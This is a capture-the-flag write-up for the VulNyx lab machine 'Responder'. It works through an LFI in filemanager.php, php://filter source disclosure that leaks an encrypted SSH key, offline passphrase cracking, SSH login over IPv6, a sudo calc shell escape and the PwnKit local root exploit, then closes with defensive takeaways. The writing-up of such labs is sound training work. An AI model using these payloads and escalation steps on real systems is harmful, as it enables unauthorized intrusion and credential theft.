# VulNyx Write-Up: Responder

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | Responder                            |
| OS         | Linux (Debian 10 "Buster")           |
| Target IP  | `10.0.0.34` (IPv6 `fe80::a00:27ff:fe43:6b40`) |
| Author     | Samurai                              |
| Date       | December 22, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration — File Manager LFI](#2-web-enumeration--file-manager-lfi)
3. [Initial Access — PHP Source Disclosure → SSH over IPv6](#3-initial-access--php-source-disclosure--ssh-over-ipv6)
4. [Lateral Movement — `sudo calc` (GTFOBins)](#4-lateral-movement--sudo-calc-gtfobins)
5. [Privilege Escalation — CVE-2021-4034 (PwnKit)](#5-privilege-escalation--cve-2021-4034-pwnkit)
6. [Summary](#6-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, which hands off to **Nmap** for service and version detection:

```bash
rustscan -a 10.0.0.34 --ulimit 5000
```

```text
Open 10.0.0.34:80

PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
MAC Address: 08:00:27:43:6B:40 (Oracle VirtualBox virtual NIC)
```

**Open Ports (IPv4):**

| Port | Service | Version / Notes                 |
|------|---------|---------------------------------|
| 80   | HTTP    | `Apache/2.4.38 (Debian)`        |

Only a single port answered over IPv4 — **TCP 80**. Notably, there is **no SSH on IPv4**; that detail becomes the crux of initial access later. Nmap resolved the host as `responder.localdomain`.

---

## 2. Web Enumeration — File Manager LFI

Content discovery against port 80 was run with **ffuf**. A `POST`-method sweep surfaced a `filemanager.php` endpoint that issued a `302` redirect:

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-files.txt \
     -u http://10.0.0.34/FUZZ -X POST
```

```text
index.html         [Status: 200, Size: 31]
filemanager.php    [Status: 302, Size: 0]
```

`filemanager.php` returned no content on its own, implying it expected a parameter. The parameter name was brute-forced by probing for one that would return `/etc/passwd`, filtering out empty (size `0`) responses:

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt \
     -u 'http://10.0.0.34/filemanager.php?FUZZ=/etc/passwd' -fs 0
```

```text
random    [Status: 302, Size: 1430]
```

The parameter **`random`** produced a `1430`-byte response — a **Local File Inclusion**. Despite the `302 Location: /` redirect, the included file contents are still rendered in the body:

```bash
curl 'http://10.0.0.34/filemanager.php?random=/etc/passwd'
```

```text
root:x:0:0:root:/root:/bin/bash
...
elliot:x:1001:1001::/home/elliot:/bin/bash
rohit:x:1002:1002::/home/rohit:/bin/bash
```

Two interactive users of interest: **`elliot`** (UID 1001) and **`rohit`** (UID 1002).

---

## 3. Initial Access — PHP Source Disclosure → SSH over IPv6

Because the inclusion is a raw `include()`, the **`php://filter`** wrapper can be abused to base64-encode and exfiltrate the source of the PHP files themselves rather than executing them. Dumping the vulnerable script's own source confirmed the flaw and leaked a secret left in a comment block:

```bash
curl 'http://10.0.0.34/filemanager.php?random=php://filter/read=convert.base64-encode/resource=filemanager.php' | base64 -d
```

```php
<?php
    $filename = $_GET['random'];
    include($filename);
    header('Location:/');
/*
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: DES-EDE3-CBC,411124D3C302D4F4
XC2kbWNBYa20zDArT6BMeCgKa9oRs8T5sCVws1wGik8ZWChF4h6N9TzDnDGEMUPG
... (truncated) ...
lB/vwbCo9CcBZt7lM91Hl60ZlhLsOa/69PAeC3cZR2Z1svVk1gcDrw==
-----END RSA PRIVATE KEY-----
*/
?>
```

The source confirms the trivial LFI (`include($_GET['random'])`) and, more importantly, embeds an **encrypted RSA private key**. The key was saved to `id_rsa` and its passphrase cracked offline with **`ssh2john`** + **John the Ripper** against `rockyou.txt`:

```bash
ssh2john id_rsa > id_rsa.john
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.john
```

```text
elliott          (id_rsa)
1g 0:00:00:00 DONE (2026-12-22 12:47)
```

Passphrase: **`elliott`** (for the `elliot` key).

**The IPv6 pivot.** SSH is not exposed on IPv4 (recon showed only port 80), so the key alone is not immediately usable — the SSH service is reachable only over **IPv6**. The link-local address was recovered through the same LFI by reading the kernel's IPv6 interface table:

```bash
curl 'http://10.0.0.34/filemanager.php?random=php://filter/read=convert.base64-encode/resource=/proc/net/if_inet6' | base64 -d
```

```text
fe800000000000000a0027fffe436b40 02 40 20 80   enp0s3
```

That hex expands to the link-local address **`fe80::a00:27ff:fe43:6b40`** on `enp0s3`. An IPv6 Nmap scan confirmed SSH listening there:

```bash
nmap -6 -p- -sV --min-rate 2000 'fe80::a00:27ff:fe43:6b40%wlan0'
```

```text
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
```

Logging in over IPv6 with the recovered key and passphrase landed a shell as **`elliot`** (the scope ID `%wlan0` is the attacker's interface):

```bash
ssh -i id_rsa elliot@fe80::a00:27ff:fe43:6b40%wlan0
# passphrase: elliott
```

```text
Linux responder 4.19.0-17-amd64 #1 SMP Debian 4.19.194-3 x86_64
elliot@responder:~$
```

> **Note:** after a machine reset the addresses changed to IPv4 `10.0.0.253` / IPv6 `fe80::a00:27ff:feb4:39d6`. Re-derive the current link-local address from `/proc/net/if_inet6` if the box has been rebooted.

---

## 4. Lateral Movement — `sudo calc` (GTFOBins)

Checking `elliot`'s `sudo` rights revealed passwordless execution of `/usr/bin/calc` **as the user `rohit`**:

```bash
elliot@responder:~$ sudo -l
```

```text
User elliot may run the following commands on responder:
    (rohit) NOPASSWD: /usr/bin/calc
```

`calc` is the C-style arbitrary-precision calculator, a known [GTFOBins](https://gtfobins.github.io/) shell-escape vector — a `!` prefix runs an arbitrary command from inside its REPL. Running it under `sudo` as `rohit` and escaping to a shell pivots laterally:

```bash
elliot@responder:~$ sudo -u rohit /usr/bin/calc
```

```text
C-style arbitrary precision calculator (version 2.12.7.2)
[Type "exit" to exit, or "help" for help.]

; !/bin/bash
rohit@responder:/home/elliot$
```

**User flag:**

```bash
rohit@responder:~$ cat user.txt
38ea4aa29dd3f88ad4b800af12ea42cb
```

---

## 5. Privilege Escalation — CVE-2021-4034 (PwnKit)

The host is Debian 10 with a vulnerable **`polkit`** (`pkexec`) package, exposing **CVE-2021-4034 ("PwnKit")** — a memory-corruption flaw in `pkexec` that yields a root shell from any unprivileged account. The three-file PoC ([Exploit-DB 50689](https://www.exploit-db.com/exploits/50689), ryaagard's `Makefile` / `evil-so.c` / `exploit.c` variant) was compiled and run on the target:

```bash
rohit@responder:/tmp$ gcc -shared -o evil.so -fPIC evil-so.c
rohit@responder:/tmp$ gcc exploit.c -o exploit
rohit@responder:/tmp$ ./exploit
```

```text
# whoami
root
```

**Root flag:**

```bash
# cat /root/root.txt
2df90c7733e54427419eee2134ebde5e
```

---

## 6. Summary

| Phase                | Technique                                                                 | Result                                      |
|----------------------|---------------------------------------------------------------------------|---------------------------------------------|
| Recon                | RustScan & Nmap                                                           | Only port `80` (Apache) on IPv4; no SSH     |
| Web Enumeration      | `ffuf` → `filemanager.php`; parameter fuzz → `random` LFI                 | `/etc/passwd` read; users `elliot`, `rohit` |
| Initial Access       | `php://filter` source disclosure → encrypted RSA key → crack → SSH over IPv6 | Shell as `elliot`                        |
| Lateral Movement     | `sudo -u rohit /usr/bin/calc` shell escape (GTFOBins)                     | Shell as `rohit`; user flag                 |
| Privilege Escalation | CVE-2021-4034 (PwnKit) `pkexec` exploit                                   | Root shell; root flag                       |

### Key Takeaways

- **Never pass user input straight into `include()`.** `filemanager.php` did `include($_GET['random'])` with no validation — a textbook LFI that, via `php://filter`, became full PHP source disclosure and leaked a private key. Validate/whitelist included paths and keep secrets out of web-served files.
- **Don't hide secrets in source comments.** The RSA private key sat in a comment block inside the script; source disclosure handed it straight to the attacker. Private keys belong outside the web root, and must not be weakly passphrased (`elliott` fell instantly to `rockyou`).
- **IPv6 is part of your attack surface.** SSH was firewalled on IPv4 but wide open on IPv6. Defenders who only harden IPv4 leave a parallel path in; attackers should always enumerate IPv6 (`/proc/net/if_inet6`, `nmap -6`).
- **Audit `sudo` allow-lists for shell-escapes.** `(rohit) NOPASSWD: /usr/bin/calc` looks harmless but `calc` is a GTFOBins binary — any interactive interpreter granted via `sudo` is a lateral/privilege-escalation primitive.
- **Patch `polkit`.** CVE-2021-4034 is a reliable local root on unpatched Debian 10. Keep `polkit`/`pkexec` current (or remove the SUID bit where unused).
